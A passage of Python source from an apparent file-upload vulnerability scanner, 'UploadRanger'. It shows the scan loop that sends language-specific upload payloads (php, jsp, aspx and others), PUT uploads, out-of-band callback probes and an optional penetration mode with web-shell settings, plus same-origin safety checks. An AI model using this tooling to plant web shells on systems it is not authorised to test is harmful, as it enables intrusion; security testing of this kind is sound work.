                "php": {"php", "phtml", "pht", "phar", "php3", "php4", "php5", "php7", "phps"},
                "jsp": {"jsp", "jspx", "jsw", "jsv", "jspf", "war"},
                "aspx": {"aspx", "ascx", "ashx", "asmx", "asax"},
                "asp": {"asp", "asa", "cer"},
                "python": {"py"},
                "perl": {"pl", "cgi"},
            }
            lang_key = (getattr(profile, "language", "") or "").strip().lower()
            preferred_exts = lang_ext_map.get(lang_key)
            if preferred_exts:
                def _payload_ext(p: dict) -> str:
                    return str(p.get("ext", "")).lower().lstrip(".")
                # 【v1.4.0 保守修正】智能优选只重排内置词库部分；source=custom
                # 的探测组（OOB/参数注入/PUT/渲染探针/用户自定义）保持队列最前，
                # 避免语言后缀优选把探测条目挤到 payload 上限截断线之后
                # （实测 WordPress 真机发现：无害渲染探针被 php 后缀优选挤出队列）。
                _custom_head = [p for p in payloads if p.get("source") == "custom"]
                _builtin_body = [p for p in payloads if p.get("source") != "custom"]
                # 稳定分区：语言相关扩展名的 payload 排前，其余排后，各自保持原相对顺序
                prioritized = [p for p in _builtin_body if _payload_ext(p) in preferred_exts]
                rest = [p for p in _builtin_body if _payload_ext(p) not in preferred_exts]
                if prioritized and rest:
                    payloads = _custom_head + prioritized + rest
                    if on_log_callback:
                        on_log_callback(
                            f"智能优选: 检测到 {getattr(profile, 'language', '')} 环境，"
                            f"{getattr(profile, 'language', '')} 系 payload 已前置"
                        )

        # 【修复 P1】payload 顺序签名：断点续扫的 resume_from 是"上一轮顺序里的位置"。
        # 重排依赖指纹结果，两轮指纹不同（目标页面变化/开关不同）时顺序不同，
        # 续扫索引会错位跳扫。签名不一致即判定顺序已变化，回退为从头扫描。
        # 【实测修复】签名源最初用 filename/desc 原文——其中含每轮随机的
        # nonce（ur_{uuid}.php）与 OOB token（ur-{rand}），导致"每一轮签名都
        # 不同 → 续扫必回退从头"，用户实测"停止→续扫又从头跑、进度对不上"
        # 即此根因。现在先把随机段归一化（本轮 nonce 与 ≥8 位连续 hex 串）
        # 再哈希：随机成分不再影响签名，指纹/参数等真实变化仍能检出。
        try:
            import hashlib as _hashlib

            def _sig_norm(text: str) -> str:
                s = text.replace(self._scan_nonce or "", "<nonce>")
                return re.sub(r"[0-9a-fA-F]{8,}", "<rnd>", s)

            order_sig_src = repr([
                (p.get("type"), p.get("ext"),
                 _sig_norm(p.get("filename") or ""),
                 _sig_norm(p.get("desc", "")))
                for p in payloads
            ])
            self._order_sig = _hashlib.sha1(order_sig_src.encode("utf-8")).hexdigest()[:16]
        except Exception:
            self._order_sig = ""
        if resume_from > 0 and resume_order_sig and self._order_sig and resume_order_sig != self._order_sig:
            if on_log_callback:
                on_log_callback(
                    f"[续扫] Payload 顺序已变化（指纹/参数与上轮不同，签名 {resume_order_sig} → {self._order_sig}），"
                    f"续扫偏移失效，回退为从头扫描"
                )
            resume_from = 0

        if on_log_callback:
            on_log_callback(
                f"本轮 Payload: {len(payloads)} 个（指纹={'开' if use_fingerprint else '关'}，"
                f"Raw上传={'开' if self._use_raw else '关'}）"
            )
            on_log_callback(f"[队列前10] {[p.get('type') for p in payloads[:10]]}")
        
        total = len(payloads)
        resume_from = max(0, min(int(resume_from or 0), total))
        scan_result.stats.update({
            "payloads_planned": total,
            "payloads_tested": 0,
            "payloads_skipped": 0,
            "stopped": False,
            "resume_from": resume_from,
        })
        if total == 0:
            if on_log_callback:
                on_log_callback("警告: 没有可用的payloads，扫描将立即结束")
            # 【修复】提前返回前同样释放客户端，避免 engine/_raw_client 泄漏
            await engine.close()
            if self._raw_client:
                self._raw_client.close()
                self._raw_client = None
            self._use_raw = False
            self._traffic_cb = None
            self._on_log_callback = None
            self.running = False
            return scan_result
        
        inferred_upload_dir = upload_dir  # 自动推断上传目录（用户未填时从响应中提取）

        if on_log_callback:
            on_log_callback(f"开始测试循环，共 {total} 个payloads")
            on_log_callback(f"第一个payload: {payloads[0].get('desc', 'unknown') if payloads else '无'}")
        
        # 发送初始进度，避免看起来卡在0%
        if progress_callback:
            progress_callback("正在初始化扫描...", 0)
        
        # 【智能后缀判定】初始化后缀统计
        ext_stats = {}  # {ext: {"success": 0, "tested": 0, "available": 0, "max_confidence": 0.0}}
        SKIP_CONFIDENCE_THRESHOLD = 0.85  # 置信度超过此值跳过后缀其他payload
        MIN_PAYLOADS_BEFORE_SKIP = 1  # 一个变体已完成真实访问验证即可切换到下一后缀
        
        # 【新增】保存扫描模式配置
        self._scan_mode = scan_mode
        self._webshell_config = webshell_config or {"enabled": False}
        
        if on_log_callback:
            on_log_callback(f"[模式] 测试模式: {'渗透测试' if scan_mode == 'penetration' else '安全测试'}")
            if self._webshell_config.get("enabled"):
                # 【修复】WebShell 密码不再明文写入日志（日志可能随报告导出）：仅保留首字符
                shell_pwd_raw = str(self._webshell_config.get('password', '默认') or '')
                masked_pwd = (shell_pwd_raw[:1] + '***') if shell_pwd_raw else '***'
                on_log_callback(f"[模式] WebShell密码: {masked_pwd}")
                on_log_callback(f"[模式] Shell类型: {self._webshell_config.get('type', '基础')}")

        # 统计每个后缀的payload数量
        for p in payloads:
            ext = p.get('ext', 'unknown')
            if ext not in ext_stats:
                ext_stats[ext] = {"success": 0, "tested": 0, "available": 0, "max_confidence": 0.0}
            ext_stats[ext]["available"] += 1

        # 【修复】定义进度更新间隔
        update_interval = max(1, min(5, total // 100))  # 至少每5个或每1%更新一次

        # 收集需要跳过的后缀
        skipped_exts = set()
        # 结果表保留每个 Payload 的完整证据；漏洞表按最终危险扩展名聚合，
        # 避免双扩展名矩阵把同一影响重复展示数十次。
        # 【修复 P2-1】续扫段从上段 ScanResult.stats['finding_keys'] 接收已报漏洞键，
        # 同一目标同一最终后缀不再重复生成 finding（此前每段新集合导致续扫漏洞数虚高）。
        reported_finding_keys = set()
        for _k in (initial_finding_keys or []):
            try:
                reported_finding_keys.add(tuple(_k))
            except TypeError:
                pass

        try:
            # 【M1】并发池主循环：asyncio.Semaphore 限流 + 全局节奏间隔。
            # 与串行版语义对齐点：
            # - resume_from 之前的 payload 不进入队列（顺序签名校验保持不变）
            # - 自适应早停：同后缀真实验证成功后，后续同后缀项在启动时跳过
            # - 停止：stop() 置 running=False 后未启动的 worker 直接退出（不决定，
            #   续扫索引落在第一个未决定下标），已在飞的请求等待完成
            # - 失败熔断：连续 ≥5 个 payload 网络失败 → aborted，未启动项不再发出
            # - log_id：engine.request_counter 为同步递增（单事件循环内原子），
            #   并发下不撞号；GUI 回调经 Qt 信号队列化，线程安全性不变
            concurrency = self._concurrency
            pace_interval = self._pace_interval
            sem = asyncio.Semaphore(concurrency)
            pace_lock = asyncio.Lock()
            loop = asyncio.get_running_loop()
            decided: dict = {}            # idx -> result（None=网络失败/异常）
            ext_skip_decided: set = set() # 因早停跳过的下标（视为已决定）
            completed_count = 0
            aborted = False

            async def _pace():
                """全局启动节奏：相邻任务启动至少间隔 pace_interval 秒（档位联动）。

                修复 A：睡眠分段检查 running/aborted——用户停止或熔断后
                立即让出槽位，避免 1200 项×0.15s 的排空延迟。
                """
                if pace_interval <= 0:
                    return
                async with pace_lock:
                    now = loop.time()
                    wait = max(0.0, self._next_launch - now)
                    self._next_launch = max(self._next_launch, now) + pace_interval
                while wait > 0:
                    if not self.running or aborted:
                        return
                    step = min(0.05, wait)
                    await asyncio.sleep(step)
                    wait -= step

            async def _worker(idx: int, payload: dict):
                nonlocal completed_count, aborted, inferred_upload_dir
                await _pace()
                async with sem:
                    if not self.running or aborted:
                        return  # 未决定：不计入 tested，续扫索引落在首个未决定项
                    ext = payload.get('ext', 'unknown')
                    if self.enable_extension_early_stop and ext in skipped_exts:
                        scan_result.stats["payloads_skipped"] += 1
                        ext_skip_decided.add(idx)
                        # 【修复 P3-1】跳过项计入完成数：进度分母是计划 payload 数，
                        # 跳过不推进会导致收尾进度停在个位数百分比。
                        completed_count += 1
                        return
                    try:
                        result = await asyncio.wait_for(
                            self._test_payload(engine, upload_url, file_param, payload,
                                               inferred_upload_dir, extra_fields),
                            timeout=60  # 单个 payload 最多60秒（含验证 GET）
                        )
                    except asyncio.CancelledError:
                        raise
                    except Exception as e:
                        scan_result.stats["payloads_tested"] += 1
                        decided[idx] = None
                        completed_count += 1  # 修复 F：异常项也计入完成数，进度可到 100%
                        if on_log_callback:
                            on_log_callback(f"[-] 测试失败: {str(e)}")
                        return

                    # 【修复 P1-3】熔断（405 连发/网络熔断）已触发时，同批仍在飞
                    # 的任务完成即丢弃（不记结果行）——否则并发窗口内的在飞请求
                    # 会继续产生结果行（实测 405 行 9 个 > 阈值 5）。
                    if aborted:
                        completed_count += 1
                        return

                    scan_result.stats["payloads_tested"] += 1
                    decided[idx] = result
                    completed_count += 1
                    # 【修复 P1-1】逐 payload 明细随 ScanResult 携带（GUI 导出与
                    # MCP uploadranger_report(include_payload_results=True) 共用）。
                    if result is not None:
                        scan_result.results.append(dict(result))

                    # 【修复 P1】连续网络失败熔断（与串行版同阈值：连续 ≥5 次）。
                    # 注：并发下"连续"退化为在飞窗口内的失败计数——任一成功即清零，
                    # 交错时可能延迟触发；失败项仍记为未决定，不产生伪证据（审计 G/B-3 已确认可接受）。
                    if result is None:
                        self._consecutive_net_errors = getattr(self, "_consecutive_net_errors", 0)
                        if self._consecutive_net_errors >= 5:
                            last_err = self._last_net_error or "未知网络错误"
                            msg = (
                                f"[中止] 连续 {self._consecutive_net_errors} 个 payload 网络失败，"
                                f"判定目标不可达，扫描已中止。最后错误: {last_err[:160]}"
                            )
                            aborted = True
                            self._aborted = True
                            self.running = False
                            scan_result.stats["aborted_reason"] = msg
                            if on_log_callback:
                                on_log_callback(msg)
                                on_log_callback(
                                    "[提示] 若目标使用自签名/证书链不完整的 HTTPS，"
                                    "请勾选『忽略TLS证书校验』后重试"
                                )
                            return

                    # 【修复 P1-3】连续 405 熔断：目标对上传端点的 POST 一律回
                    # 405（Method Not Allowed）时，不再把剩余 payload 全部打完
                    # （实测 120 项 → 119 个 405 结果行）。连续 5 个 405 且无任何
                    # 非 405 结果即判定端点不接受上传，中止剩余任务并说明原因。
                    if result is not None and int(result.get('status_code') or 0) == 405:
                        self._consecutive_405 = getattr(self, '_consecutive_405', 0) + 1
                        if self._consecutive_405 >= 5:
                            aborted = True
                            self._aborted = True
                            self.running = False
                            scan_result.stats["aborted_reason"] = (
                                f"目标对上传请求连续返回 {self._consecutive_405} 个 405 "
                                "(Method Not Allowed)，端点不接受上传，已中止剩余 Payload")
                            if on_log_callback:
                                on_log_callback(f"[中止] {scan_result.stats['aborted_reason']}")
                            return
                    else:
                        self._consecutive_405 = 0

                    # 自动推断上传目录：从首个有路径泄露的响应提取父目录
                    if result and not inferred_upload_dir:
                        leaked = result.get('path_leaked') or ''
                        if leaked and ('/' in leaked or '\\' in leaked):
                            _m = re.match(r'(https?://[^/]+)((?:/[^/]+)*/)', leaked)
                            if _m:
                                inferred_upload_dir = _m.group(1) + _m.group(2).rstrip('/')
                            else:
                                inferred_upload_dir = leaked.rsplit('/', 1)[0] if '/' in leaked else None
                            if inferred_upload_dir and on_log_callback:
                                on_log_callback(f"自动推断上传目录: {inferred_upload_dir}")

                    current_progress = int(completed_count / total * 100)

                    # 【智能后缀判定】仅真实验证成功才允许跳过；PENDING/响应推断不能触发
                    if result:
                        if ext in ext_stats:
                            ext_stats[ext]["tested"] += 1
                        confidence = result.get('success_probability', 0) / 100.0
                        is_success = bool(
                            result.get('verified_upload') or
                            result.get('verified_execution') or
                            result.get('verification', {}).get('verified')
                        )
                        if ext in ext_stats:
                            if confidence > ext_stats[ext]["max_confidence"]:
                                ext_stats[ext]["max_confidence"] = confidence
                            if is_success:
                                ext_stats[ext]["success"] += 1
                        if self.enable_extension_early_stop and ext not in skipped_exts and ext in ext_stats:
                            stats = ext_stats[ext]
                            if stats["tested"] >= MIN_PAYLOADS_BEFORE_SKIP and stats["success"] >= 1:
                                skipped_exts.add(ext)
                                if on_log_callback:
                                    on_log_callback(f"[智能后缀] .{ext.lstrip('.')} 已真实验证，跳过同后缀后续 Payload")
                                if progress_callback:
                                    progress_callback(f"[智能] .{ext.lstrip('.')} 已确认，扫描下一种后缀", current_progress)

                    # 漏洞发现（按目标+最终扩展名去重，回调顺序与串行版一致语义）
                    if result and result.get('is_vulnerability'):
                        finding = result.get('finding')
                        if finding:
                            filename = (result.get('filename') or '').lower()
                            final_ext = filename.rsplit('.', 1)[-1] if '.' in filename else 'unknown'
                            finding_key = (target_url.rstrip('/').lower(), final_ext)
                            if finding_key not in reported_finding_keys:
                                reported_finding_keys.add(finding_key)
                                scan_result.findings.append(finding)
                                scan_result.stats["vulns_found"] += 1
                                print(f"[AsyncScanner] 发现漏洞: {finding.name}", file=sys.stderr, flush=True)
                                if self._on_finding_callback:
                                    self._on_finding_callback(finding)
                                if on_log_callback:
                                    on_log_callback(f"[+] 发现漏洞: {finding.name}")
                            else:
                                result['duplicate_finding'] = True

                    scan_result.stats["total_requests"] = engine.request_counter

                    # 进度更新（按完成数节流；repaint 刷新沿用串行版机制）
                    if progress_callback and (completed_count == 1
                                              or completed_count % update_interval == 0
                                              or completed_count == total):
                        progress_callback(f"测试 {payload.get('desc', 'unknown')} ({completed_count}/{total})",
                                          current_progress)
                        if hasattr(progress_callback, '__self__') and hasattr(progress_callback.__self__, 'repaint'):
                            progress_callback.__self__.repaint()
                    if on_log_callback and completed_count % 50 == 0:
                        on_log_callback(f"测试进度: {completed_count}/{total}")

            pending_tasks = [
                asyncio.create_task(_worker(i, p))
                for i, p in enumerate(payloads) if i >= resume_from
            ]
            if pending_tasks:
                # 修复 E：return_exceptions 隔离单个 worker 回调异常，
                # 不让一个异常取消整批在飞请求（引擎随后才在 finally 关闭）。
                _outcomes = await asyncio.gather(*pending_tasks, return_exceptions=True)
                for _o in _outcomes:
                    if isinstance(_o, Exception) and not isinstance(_o, asyncio.CancelledError):
                        if on_log_callback:
                            on_log_callback(f"[-] worker 异常（已隔离）: {type(_o).__name__}: {str(_o)[:160]}")

            # 用户停止（非熔断中止）时记录续扫索引：第一个未决定下标。
            # 早停跳过视为已决定（与串行版"跳过项早于停止点、续扫不回扫"一致）。
            if not self.running and not aborted:
                next_idx = total
                for i in range(resume_from, total):
                    if i not in decided and i not in ext_skip_decided:
                        next_idx = i
                        break
                self._last_progress = next_idx
                scan_result.stats["stopped"] = True
                scan_result.stats["next_payload_index"] = next_idx
                scan_result.stats["payloads_order_sig"] = getattr(self, "_order_sig", "")
                if on_log_callback:
                    on_log_callback(f"扫描被停止，续扫索引: {next_idx}/{total}")

            # 【M4】带外验证轮询：扫描结束后按 token 逐个轮询（每个上限 10 秒）。
            # OOB 命中为独立证据类型，不改动既有 PENDING→同源验证→执行确认三级链。
            if self._oob is not None and self._oob.is_configured and self._oob_tokens:
                if on_log_callback:
                    on_log_callback(f"[OOB] 开始轮询 {len(self._oob_tokens)} 个带外探针 token（每个上限 10 秒）")
                for tag, tok in self._oob_tokens:
                    try:
                        hit = await self._oob.poll_async(tok, timeout=10)
                    except Exception as poll_exc:
                        hit = None
                        if on_log_callback:
                            on_log_callback(f"[OOB] 轮询异常（忽略）: {poll_exc}")
                    if hit:
                        oob_key = (target_url.rstrip('/').lower(), f"oob:{tag}")
                        if oob_key in reported_finding_keys:
                            continue
                        reported_finding_keys.add(oob_key)
                        finding = self.analyzer.create_finding(
                            name=f"OOB 带外回调确认（{tag}）",
                            description=(
                                "带外探针 token 收到目标侧回连回调：确认目标在处理上传内容时"
                                "存在外部实体解析或远程引用加载行为（独立证据类型，与上传验证链互补）"
                            ),
                            risk_level=RISK_HIGH,
                            confidence=CONFIDENCE_HIGH,
                            url=target_url,
                            payload=tok,
                            proof=f"OOB 平台命中: {str(hit.get('data'))[:300]}",
                            remediation="XML 解析器禁用外部实体；图片/文档处理管线禁用远程资源加载",
                            request_data=f"OOB token={tok} tag={tag}（探针 payload 见结果表 type=oob_*）",
                            response_data=str(hit)[:800],
                        )
                        scan_result.findings.append(finding)
                        scan_result.stats["vulns_found"] += 1
                        scan_result.stats["oob_hits"] = scan_result.stats.get("oob_hits", 0) + 1
                        print(f"[AsyncScanner] OOB 命中: {tag} {tok}", file=sys.stderr, flush=True)
                        if self._on_finding_callback:
                            self._on_finding_callback(finding)
                        if on_log_callback:
                            on_log_callback(f"[+] OOB 命中: {tag} token={tok}")

        finally:
            # 【修复 低】扫描结束时以引擎计数器为准回填真实流量总数
            try:
                scan_result.stats["total_requests"] = engine.request_counter
            except Exception:
                pass
            await engine.close()
            if self._raw_client:
                self._raw_client.close()
                self._raw_client = None
            self._use_raw = False
            self._traffic_cb = None
            self._on_log_callback = None
        scan_result.end_time = datetime.now()
        scan_result.stats.setdefault("next_payload_index", total)
        # 【P2-1】本轮全部已报漏洞键随 stats 导出（含 OOB 键），续扫段据此跨段去重
        scan_result.stats["finding_keys"] = [[a, b] for a, b in reported_finding_keys]
        self.running = False
        
        if on_log_callback:
            on_log_callback("扫描完成")
        
        return scan_result
    
    async def _run_blocking(self, fn, *args):
        """在executor中运行阻塞函数"""
        loop = asyncio.get_running_loop()
        # 【修复】添加超时保护，避免永久阻塞
        try:
            result = await asyncio.wait_for(
                loop.run_in_executor(None, lambda: fn(*args)),
                timeout=30  # 最多等待30秒
            )
            return result
        except asyncio.CancelledError:
            raise
        except Exception as e:
            raise
    
    async def _test_payload(self, 
                           engine: AsyncHTTPClient, 
                           target_url: str, 
                           file_param: str, 
                           payload: dict,
                           upload_dir: Optional[str] = None,
                           extra_fields: Optional[dict] = None) -> Optional[dict]:
        """测试单个payload"""
        on_log_callback = self._on_log_callback
        content = payload['content']
        # 【修复】请求按类型自动变化：mime_fake 系仍优先用伪造 Content-Type，
        # 其余 payload 的文件 part Content-Type 按扩展名自动匹配（不再一律
        # application/octet-stream），降低单一指纹特征。
        content_type = payload.get('fake_content_type') or self._mime_for_ext(payload.get('ext', ''))

        # 【M2】参数注入：payload 携带 extra_fields_override 时叠加到基础附加
        # 字段之上（只覆盖注入键，其余字段保持），不修改 file 字段本体。
        eff_extra_fields = dict(extra_fields or {})
        _override = payload.get("extra_fields_override")
        if isinstance(_override, dict) and _override:
            eff_extra_fields.update(_override)

        # 【M6】二次渲染探针：两阶段流程（上传→回读对比→稳定区变体→复验）
        if str(payload.get("type", "")).startswith("render_probe"):
            _rp_result = await self._run_render_probe(
                engine, target_url, file_param, payload, upload_dir)
            # 修复：渲染探针提前返回，必须显式分发结果回调
            # （否则 GUI 结果表/报告逐 payload 明细看不到 M6 条目）
            if self._on_result_callback and not getattr(self, "_aborted", False):
                try:
                    self._on_result_callback(_rp_result)
                except Exception:
                    pass
            return _rp_result

        # 处理文件名
        if payload.get('filename'):
            actual_filename = payload['filename']
        else:
            rand_suffix = str(random.randint(1000, 9999))
            actual_filename = f"test_{rand_suffix}.{payload['ext']}"
        # 共享上传目录中可能存在其他扫描的同名文件；每轮使用唯一前缀，防止 stale 文件污染验证。
        actual_filename = self._unique_scan_filename(actual_filename)

        # 【M3】raw-body PUT 通道：OPTIONS 探测确认支持后才会生成该 payload。
        # PUT 目标必须过同源门禁（与验证 URL 同等约束）。
        # （修复 B-1：本块必须在 actual_filename 赋值之后，否则 UnboundLocalError）
        put_mode = str(payload.get("method", "")).upper() == "PUT"
        put_url = ""
        if put_mode:
            put_url = build_put_target(target_url, actual_filename)
            if not safe_verification_url(put_url, target_url):
                if self._on_log_callback:
                    self._on_log_callback(f"[安全] 拒绝跨域/私网 PUT 目标: {put_url}")
                return None
        
        # 【新增】用于保存流量日志对象，以便后续更新 is_success
        _current_log = None
        
        # 上传文件（Raw 字节级 multipart / httpx multipart / raw-body PUT）
        try:
            if put_mode:
                # 【M3】raw-body PUT：Content-Type 可控、body 为文件原始字节
                response = await engine.request(
                    "PUT", put_url, content=content,
                    headers={"Content-Type": content_type},
                )
                _current_log = engine.last_traffic_log
            elif self._request_template is not None:
                response = await self._send_template_payload(engine, actual_filename, content, content_type)
            elif self._use_raw and self._raw_client:
                # 【修复 P0 并发竞态】并发 worker 经 executor 线程池调用同一
                # RawHTTPClient：单 socket 复用 + 每请求 self.close() 会互相
                # 踩踏（WinError 10038、30~60% 请求失败与漏报）。改为每请求
                # clone 出独立实例（独立 socket 生命周期；cookies/自定义头
                # 共享同一会话池），上传完成立即回收。
                _rc = self._raw_client.clone()
                try:
                    raw_resp = await self._run_blocking(
                        _rc.upload_file,
                        target_url,
                        file_param,
                        actual_filename,
                        content,
                        content_type,
                        self._next_boundary(),  # 【新增】multipart 边界按请求轮换
                        None,
                        eff_extra_fields,
                    )
                finally:
                    _rc.close()
                _current_log = self._log_raw_traffic(
                    engine, "POST", target_url,
                    f"[field={file_param} file={actual_filename}]",
                    raw_resp,
                )
                response = wrap_raw_response(raw_resp, target_url)
                # 防止不同 RawHTTPResponse 包装路径丢失原始请求，显式再次透传。
                response.raw_request = getattr(raw_resp, "raw_request", b"") or b""
            else:
                response = await engine.upload_file(
                    url=target_url,
                    file_field_name=file_param,
                    filename=actual_filename,
                    file_content=content,
                    content_type=content_type,
                    extra_data=eff_extra_fields,
                )
                _current_log = engine.last_traffic_log
        except Exception as e:
            # 【修复 P1】上传异常不能再静默吞掉：网络不可达/证书校验失败时每个
            # payload 都在这里被吞，用户只看到"扫描完成 0 结果"（误导性拉满）。
            # 改为上报到扫描日志（限频前 5 条），并标记连续失败供主循环熔断。
            self._consecutive_net_errors = getattr(self, "_consecutive_net_errors", 0) + 1
            self._last_net_error = f"{type(e).__name__}: {e}"
            if self._on_log_callback and self._consecutive_net_errors <= 5:
                self._on_log_callback(
                    f"[错误] 上传异常 ({actual_filename}): {type(e).__name__}: {str(e)[:160]}"
                )
            return None

        # 成功拿到响应即清零连续失败计数
        self._consecutive_net_errors = 0

        # 分析上传响应（【M7】画像提供 JSON 成功字段提示，如 source_url/url）
        _success_hints = None
        if self._app_profile and getattr(self._app_profile, "success_fields", None):
            _success_hints = self._app_profile.success_fields
        analysis = self.analyzer.analyze_upload_response(response, actual_filename, json_success_hints=_success_hints)
        
        # 如果分析结果为None，设置默认值
        if analysis is None:
            analysis = {'is_success': False, 'success_probability': 0, 'confidence_level': 'low', 
                       'is_redirect': False, 'length': 0, 'decision_reasons': [], 'verify_filenames': [actual_filename]}
        
        followed_redirect = False
        redirect_response = None
        # 增强:安全的重定向跟进：302跳转到详情页时提取文件名
        redirect_location = response.headers.get("location", "") or response.headers.get("Location", "")
        if 300 <= response.status_code < 400 and redirect_location:
            try:
                # 只跟进一次，设置2秒超时避免卡住
                redirect_url = urljoin(target_url, redirect_location)
                if not safe_verification_url(redirect_url, target_url):
                    if self._on_log_callback:
                        self._on_log_callback(f"[安全] 拒绝跨域或私网重定向验证: {redirect_url}")
                    raise ValueError("redirect URL blocked")
                redirect_response = await asyncio.wait_for(
                    engine.check_file_existence(redirect_url),
                    timeout=2.0
                )
                redirect_log = getattr(engine, "last_traffic_log", None)
                if redirect_log is not None and _current_log is not None:
                    redirect_log.parent_log_id = _current_log.id
                    redirect_log.is_verification = True
                if redirect_response and redirect_response.status_code == 200:
                    followed_redirect = True
                    redirect_analysis = self.analyzer.analyze_upload_response(
                        redirect_response, actual_filename
                    )
                    if redirect_analysis.get('path_leaked') and not analysis.get('path_leaked'):
                        analysis['path_leaked'] = redirect_analysis['path_leaked']
                    if redirect_analysis.get('server_filename'):
                        analysis['server_filename'] = redirect_analysis['server_filename']
                    for name in redirect_analysis.get('verify_filenames', []):
                        if name not in analysis['verify_filenames']:
                            analysis['verify_filenames'].append(name)
                    analysis['decision_reasons'].append('已分析重定向后的响应内容')
                    # 从跳转后的响应中提取服务端文件名
                    redirect_server_filename = self.analyzer._extract_server_filename_from_html(redirect_response.text)
                    if redirect_server_filename and redirect_server_filename != actual_filename:
                        analysis['server_filename'] = redirect_server_filename
            except Exception:  # 【修复】裸 except 会吞 CancelledError，导致取消失效
                pass
        # 格式化请求头和响应头
        request_evidence = ""
        if isinstance(response, ScanHttpResponse):
            # 【修复】从 raw_request 中提取真正的 HTTP 请求头和请求体
            req_headers = ""
            req_body = ""
            if hasattr(response, 'raw_request') and response.raw_request:
                raw_req = response.raw_request
                try:
                    # Raw 请求按 latin-1 保留每个字节，保证 multipart body、boundary、Cookie 不丢失。
                    request_evidence = raw_req.decode('latin-1', errors='replace')
                    hdr_end = raw_req.find(b"\r\n\r\n")
                    if hdr_end != -1:
                        # 提取请求头（包括第一行请求行）
                        req_headers = raw_req[:hdr_end].decode('utf-8', errors='replace')
                        # 提取请求体
                        req_body = engine._format_request_body(raw_req[hdr_end + 4:])
                    else:
                        # 如果没有分隔符，整个内容作为请求头
                        req_headers = raw_req.decode('utf-8', errors='replace')
                except Exception:  # 【修复】裸 except 会吞 CancelledError，导致取消失效
                    req_headers = f"POST {target_url} HTTP/1.1"
                    req_body = ""
            else:
                # 没有 raw_request 时的回退
                # Raw 上传路径理论上应携带 raw_request；若第三方响应包装丢失，
                # 仍现场重建一个可复制的完整 multipart 请求。
                try:
                    fallback_template = getattr(self, "_request_template", None)
                    if fallback_template is not None:
                        fallback_template = mutate_file(fallback_template, file_param, actual_filename, content, content_type)
                        raw_fallback = build_raw_request(fallback_template)
                    else:
                        from .request_template import RequestTemplate, FilePart
                        from urllib.parse import urlparse
                        parsed_target = urlparse(target_url)
                        host = parsed_target.netloc
                        boundary = f"----UploadRanger{self._scan_nonce}"
                        body = (
                            f"--{boundary}\r\nContent-Disposition: form-data; name=\"{file_param}\"; filename=\"{actual_filename}\"\r\n"
                            f"Content-Type: {content_type}\r\n\r\n"
                        ).encode("latin-1", errors="replace") + content + f"\r\n--{boundary}--\r\n".encode()
                        cookie_header = "; ".join(f"{k}={v}" for k, v in getattr(engine, "cookies", {}).items())
                        cookie_line = f"Cookie: {cookie_header}\r\n" if cookie_header else ""
                        raw_fallback = (
                            f"POST {parsed_target.path or '/'}{('?' + parsed_target.query) if parsed_target.query else ''} HTTP/1.1\r\n"
                            f"Host: {host}\r\nUser-Agent: {engine.headers.get('User-Agent', '')}\r\n{cookie_line}"
                            f"Content-Type: multipart/form-data; boundary={boundary}\r\n"
                            f"Content-Length: {len(body)}\r\n"
                        ).encode("latin-1", errors="replace") + b"\r\n" + body
                    request_evidence = raw_fallback.decode("latin-1", errors="replace")
                    hdr_end = raw_fallback.find(b"\r\n\r\n")
                    req_headers = raw_fallback[:hdr_end].decode("latin-1", errors="replace") if hdr_end >= 0 else request_evidence
                    req_body = engine._format_request_body(raw_fallback[hdr_end + 4:]) if hdr_end >= 0 else ""
                except Exception:
                    req_headers = f"POST {target_url} HTTP/1.1\r\nHost: {target_url.split('://', 1)[-1].split('/', 1)[0]}\r\nContent-Type: multipart/form-data"
                    req_body = ""
        else:
            # 【修复】httpx.Response 类型：构建完整的 HTTP 请求（包括请求行）
            req_method = getattr(response.request, 'method', 'POST')
            req_url = str(getattr(response.request, 'url', target_url))
            # 提取路径部分（去掉 scheme 和 host）
            from urllib.parse import urlparse
            parsed = urlparse(req_url)
            req_path = parsed.path + (f"?{parsed.query}" if parsed.query else "")
            if not req_path:
                req_path = "/"
            req_line = f"{req_method} {req_path} HTTP/1.1"
            req_headers = req_line + "\n" + "\n".join([f"{k}: {v}" for k, v in response.request.headers.items()])
            # 从 httpx 请求中获取请求体
            req_body = ""
            try:
                if hasattr(response.request, 'content') and response.request.content:
                    req_body = engine._format_request_body(response.request.content)
            except:
                pass
            try:
                raw_headers = req_headers.replace("\n", "\r\n").encode("latin-1", errors="replace")
                raw_content = bytes(getattr(response.request, 'content', b"") or b"")
                request_evidence = (raw_headers + b"\r\n\r\n" + raw_content).decode("latin-1", errors="replace")
            except Exception:
                request_evidence = f"{req_headers}\r\n\r\n{req_body}"
        res_headers = "\n".join([f"{k}: {v}" for k, v in response.headers.items()])
        
        # 【修复】将相对路径转换为完整URL
        path_leaked = analysis.get('path_leaked') or ''
        if path_leaked and not path_leaked.startswith('http'):
            # 相对路径，转换为完整URL
            from urllib.parse import urljoin
            path_leaked = urljoin(target_url, path_leaked)
        
        # 构建结果字典
        result = {
            'filename': actual_filename,
            'payload_type': payload.get('type', 'unknown'),
            'payload_source': payload.get('source', 'builtin'),
            'strategy': payload.get('strategy', ''),
            'description': payload.get('desc', ''),
            'status_code': response.status_code,
            'is_success': analysis['is_success'],
            'is_redirect': analysis.get('is_redirect', False),
            'success_probability': analysis['success_probability'],
            'path_leaked': path_leaked,
            'response_length': analysis['length'],
            'confidence_level': analysis.get('confidence_level', 'low'),
            'decision_reasons': analysis.get('decision_reasons', []),
            'server_filename': analysis.get('server_filename'),
            'followed_redirect': followed_redirect,
            'log_id': _current_log.id if _current_log is not None else None,
            'verification_log_id': None,
            'verification_attempts': [],
            'is_vulnerability': False,
            'finding': None,
            'request_headers': req_headers,
            'request_body': req_body,  # 添加请求体
            'response_headers': res_headers,
            # 【修复 P2】结果 dict 字节/文本封顶：每行全量驻留会在大响应场景
            # 内存暴涨（n≤1200 行 × 10MB 级响应）。1MB 对人工复核足够；
            # 判定/证据链用的是实时 check_resp/traffic，不受此截断影响。
            'response_body': (response.text[:1_048_576]
                              + (f"\n\n[已截断：共 {len(response.text)} 字符]" if len(response.text) > 1_048_576 else "")),
            'response_body_bytes': _cap_bytes(getattr(response, 'content', b'') or b'')
        }
        if followed_redirect:
            extra = f"重定向跟进: {redirect_location}"
            result['decision_reasons'] = (result.get('decision_reasons', []) + [extra])[:10]
        
        # 【红队方案】验证优先：所有上传都尝试验证，仅验证成功才判定成功
        verified_execution = False
        verified_upload = False
        verification_url = None
        
        # 提取验证候选文件名
        candidates = analysis.get('verify_filenames') or [actual_filename]
        # Flask/Werkzeug secure_filename 将隐藏文件 .htaccess 规范化为 _htaccess。
        if actual_filename.lower() == ".htaccess" and "_htaccess" not in candidates:
